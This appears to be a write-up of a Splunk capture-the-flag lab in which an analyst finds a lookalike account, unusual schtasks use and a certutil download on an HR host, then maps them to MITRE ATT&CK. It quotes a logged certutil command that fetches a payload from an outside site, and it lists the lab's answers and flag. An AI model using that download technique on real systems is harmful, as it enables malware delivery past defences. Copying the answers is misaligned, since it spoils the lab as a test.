<div align="center">

# 🖥️ COMPROMISED HOST INVESTIGATION

**`> FIND THE IMPOSTER. TRACE THE DOWNLOAD. NAME THE LOLBIN.`**

![type](https://img.shields.io/badge/type-hands--on%20lab-ff9f1c?style=for-the-badge&labelColor=000000)
![role](https://img.shields.io/badge/role-SOC%20analyst-ff9f1c?style=for-the-badge&labelColor=000000)
![tool](https://img.shields.io/badge/tool-Splunk-ff9f1c?style=for-the-badge&labelColor=000000)
![status](https://img.shields.io/badge/status-pwned-ff9f1c?style=for-the-badge&labelColor=000000)

</div>

---

## `$ whoami`

Write-up of a host-centric Splunk investigation. An IDS flagged suspicious process execution and indicated that a host from the **HR department** was compromised: tools used for network information gathering and scheduled tasks had been run. Only **process creation logs (Event ID 4688)** could be pulled, and they were ingested into the `win_eventlogs` index.

Goal: find an imposter account, identify who ran scheduled tasks, find the legitimate system binary (LOLBin) abused to download a payload, and trace the payload back to its source.

### The network

| Department | Users |
|------------|-------|
| IT | James, Moin, Katrina |
| HR | Haroon, Chris, Diana |
| Marketing | Bell, Amelia, Deepak |

Knowing who belongs where is what makes anomalies visible: an HR user doing IT work stands out.

## `$ cat findings.txt`

| Question | Finding |
|----------|---------|
| Events in March 2022 | **13,959** |
| Imposter account | **`Amel1a`** |
| HR user running scheduled tasks | **`Chris.fort`** |
| HR user who downloaded a payload | **`haroon`** (host `HR_01`) |
| LOLBin used | **`certutil.exe`** |
| Date of execution | **2022-03-04** |
| Download site | **`controlc.com`** |
| File saved on the host | **`benign.exe`** |
| URL | **`https://controlc.com/e4d11035`** |
| Secret code on the page | **`THM{KJ&*H^B0}`** |

## 📑 Table of contents

- [🧰 1. Setup and scope](#-1-setup-and-scope)
- [👤 2. Finding the imposter](#-2-finding-the-imposter)
- [📅 3. Scheduled tasks from HR](#-3-scheduled-tasks-from-hr)
- [📥 4. The download](#-4-the-download)
- [📄 5. The payload source](#-5-the-payload-source)
- [🔍 Useful queries](#-useful-queries)
- [🧾 Indicators of compromise](#-indicators-of-compromise)
- [🧭 MITRE ATT&CK mapping](#-mitre-attck-mapping)
- [💡 Takeaways](#-takeaways)

---

## 🧰 1. Setup and scope

![Splunk home](images/01-splunk-home.png)

The work happens in **Search and Reporting**. Searching the index with the time range set to **All time**:

```
index=win_eventlogs
```

![All events](images/02-splunk-all-events.png)

**13,959 events**, each a process creation (`Category: Process Creation`, `EventID: 4688`). Useful fields: `UserName`, `HostName` (for example `HR_02`), `ProcessName`, `CommandLine`, `EventTime`.

To confirm the whole data set belongs to March 2022:

```
index=win_eventlogs | stats min(_time) as first max(_time) as last
| eval first=strftime(first,"%F"), last=strftime(last,"%F")
```

![Time range check](images/03-splunk-time-range-check.png)

First event **2022-03-04**, last event **2022-03-08**, so all 13,959 events are in March 2022.

---

## 👤 2. Finding the imposter

Grouping by user is the first step in almost any host investigation:

```
index=win_eventlogs | stats count by UserName | sort - count
```

![Events per user](images/04-splunk-users.png)

| User | Events |
|------|--------|
| SYSTEM | 3325 |
| Moin | 1357 |
| James | 1336 |
| Katrina | 1274 |
| haroon | 1137 |
| Chris.fort | 1130 |
| deepak | 1118 |
| Daina | 1106 |
| Bell | 1104 |
| Amelia | 1071 |
| **Amel1a** | **1** |

**`Amel1a`** is the imposter: it looks like `Amelia`, but the letter `i` is replaced by the digit `1`, and it has a single event while real users have thousands. A lookalike name with almost no activity next to a real user is a classic sign of an account built to blend in. `Daina` is not an imposter: its volume matches the others, so it is just a spelling variation of Diana.

---

## 📅 3. Scheduled tasks from HR

The scenario mentions scheduled tasks, which are created with `schtasks`:

```
index=win_eventlogs schtasks* | stats count by UserName
```

![schtasks by user](images/05-splunk-schtasks-users.png)

| User | Department | `schtasks` events |
|------|------------|-------------------|
| James | IT | 32 |
| Moin | IT | 28 |
| Katrina | IT | 26 |
| **Chris.fort** | **HR** | **1** |

The three IT users run `schtasks` routinely, which is part of their job. An **HR user** has no reason to create scheduled tasks, and a single event from someone who should not be doing it is the anomaly: **`Chris.fort`**.

---

## 📥 4. The download

Searching for network activity in the process command lines:

```
index=win_eventlogs *http* | table _time UserName HostName ProcessName CommandLine
```

![certutil download](images/06-splunk-certutil-download.png)

One event:

| Field | Value |
|-------|-------|
| Time | 2022-03-04 10:38:28 |
| User | `haroon` (HR) |
| Host | `HR_01` |
| Process | `C:\Windows\System32\certutil.exe` |
| Command | `certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe` |

`certutil` is a legitimate Windows binary for certificate management. With `-urlcache -f` it downloads any file from a URL, which makes it a classic **living-off-the-land binary (LOLBin)**: it is signed by Microsoft, present on every Windows host, and rarely blocked. The payload was saved as **`benign.exe`**, a name chosen to look harmless, and it came from `controlc.com`, a public text sharing site.

---

## 📄 5. The payload source

The URL from the command line was opened in an isolated browser, never on a normal workstation.

![Payload source page](images/07-payload-source-page.png)

The page is a text file named `flag.txt` (13 characters, one line) containing the secret code the alert pattern referred to: `THM{KJ&*H^B0}`.

---

## 🔍 Useful queries

| Goal | Query |
|------|-------|
| Count and scope | `index=win_eventlogs` with **All time** |
| Check the date range | `\| stats min(_time) max(_time)` |
| Events per user | `\| stats count by UserName \| sort - count` |
| Scheduled tasks | `schtasks*` then `\| stats count by UserName` |
| Network activity from processes | `*http*` then `\| table _time UserName HostName ProcessName CommandLine` |

---

## 🧾 Indicators of compromise

| Type | Value | Context |
|------|-------|---------|
| User | `haroon` on host `HR_01` | Ran the download |
| User | `Chris.fort` | HR user running `schtasks` |
| Account | `Amel1a` | Imposter account (lookalike of `Amelia`) |
| Binary | `certutil.exe -urlcache -f` | LOLBin used for download |
| URL | `https://controlc[.]com/e4d11035` | Payload source |
| Domain | `controlc[.]com` | Third-party site |
| File | `benign.exe` | Payload saved on the host |
| Date | 2022-03-04 | Execution date |

## 🧭 MITRE ATT&CK mapping

| Tactic | Technique |
|--------|-----------|
| Command and Control | T1105 Ingress Tool Transfer (`certutil -urlcache`) |
| Defense Evasion | T1218 System Binary Proxy Execution (abuse of a signed Windows binary) |
| Defense Evasion | T1036 Masquerading (`benign.exe`, lookalike account `Amel1a`) |
| Execution / Persistence | T1053.005 Scheduled Task (`schtasks`) |

## 💡 Takeaways

- **Group by user first.** `stats count by UserName` exposes accounts that should not be there, and the rare value next to a common one is often the finding.
- **Lookalike names are a real technique.** One character replaced by a digit is enough to pass a quick read of the logs.
- **Context turns noise into signals.** `schtasks` is routine for IT and suspicious for HR, which only works if you know who belongs where.
- **Signed binaries are attacker tools too.** `certutil`, `bitsadmin` and `curl` downloading from public sites should be alerted on.
- **Check the command line, not just the process name.** `certutil.exe` alone is normal, while `-urlcache -f` with a URL is not.
- **Detection ideas:** alert on `certutil` or `bitsadmin` with a URL, on `schtasks` from non-IT users, and on usernames within a small edit distance of real ones.

---

<div align="center">

`exploitcartel` ⚡ `find-the-imposter-trace-the-download`

</div>
